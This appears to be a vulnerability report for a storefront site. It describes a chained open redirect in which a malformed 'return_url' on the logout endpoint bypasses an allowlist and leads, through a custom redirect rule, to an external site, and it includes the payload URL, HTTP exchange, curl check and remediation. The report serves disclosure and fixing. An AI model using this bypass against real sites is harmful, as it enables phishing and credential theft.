## Title
Open Redirect - Aurora (`myshopify.pwnedbox.site`)

## Description
**Affected URL:** https://myshopify.pwnedbox.site/

**Affected Parameter / Field:** `return_url` on `/account/logout` chained with **Navigation -> URL redirects** (`/admin`)  

**Vulnerability Type:** Unvalidated Redirects and Forwards (Chained Open Redirect)

An **Open Redirect** vulnerability exists on **Aurora** (`https://myshopify.pwnedbox.site/`) by chaining the `/account/logout?return_url=` endpoint with the store's custom **URL redirects** feature. While the `return_url` parameter validates that the supplied domain matches `://shopify.com`, it subsequently redirects the user to the extracted path on the local storefront.

Because the store's **URL redirects** feature allows mapping arbitrary local paths (e.g., `/promo`) to external URLs (e.g., `https://bing.com`), an attacker can configure a redirect rule and craft a legitimate-looking logout link (`https://myshopify[.]pwnedbox.site/account/logout?return_url=https://://shopify.com/promo`) that bypasses the `://shopify.com` allowlist check and redirects victims off-site to an attacker-controlled domain.

## Steps to Reproduce
1. Navigate to `https://myshopify.pwnedbox.site` (**Online Store -> Navigation -> URL redirects**).
2. Under **Add URL redirect**, set **Old path** to `/promo` and **Redirect to** to `https://bing.com`, then click **Save redirect**.
3. Navigate to the crafted logout URL:
   ```text
   https://myshopify[.]pwnedbox.site/account/logout?return_url=https://://shopify.com/promo
   ```
4. Observe that `/account/logout` accepts `://shopify.com`, forwards the request to `/promo`, and the saved URL redirect rule immediately redirects the victim's browser to `https://bing.com`.

## POC (Proof of Concept)
### Payload URL for myshopify.pwnedbox.site
```text
https://myshopify[.]pwnedbox.site/account/logout?return_url=https://://shopify.com/promo
```

### HTTP Request
```http
GET /account/logout?return_url=https://://shopify.com/promo HTTP/2
Host: myshopify[.]pwnedbox.site
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml
```

### HTTP Response (Final Redirect)
```http
HTTP/2 302 Found
Content-Type: text/html; charset=UTF-8
Location: https://bing.com
```

### cURL Verification
```bash
curl -i -L "https://myshopify[.]pwnedbox.site/account/logout?return_url=https://://shopify.com/promo"
```

## Impact
An attacker can craft a malicious logout link using the trusted `https://myshopify[.]pwnedbox.site/` storefront domain and trick shoppers or store staff into clicking it to redirect them seamlessly to an attacker-controlled website. Successful exploitation allows an attacker to:
* Conduct highly convincing **phishing and credential-harvesting attacks** immediately after logging the user out (when users naturally expect a login screen).
* Distribute malware or redirect customers to fraudulent checkout/payment pages.
* Potentially chain the open redirect with **OAuth / SSO token theft** if external integrations trust `://shopify.com` return URLs.

## Remediation
* **Restrict `return_url` After Path Resolution:** Verify that the final resolved destination of `return_url` does not trigger a secondary external redirect rule, or require `return_url` to point directly to `myshopify[.]pwnedbox.site` rather than stripping the host from `://shopify.com`.
* **Disallow External Domains in URL Redirects (or Warn Users):** Restrict the **URL redirects** feature to relative internal store paths (e.g., `/collections/...`), or display an interstitial warning page whenever a redirect rule points to an external domain.
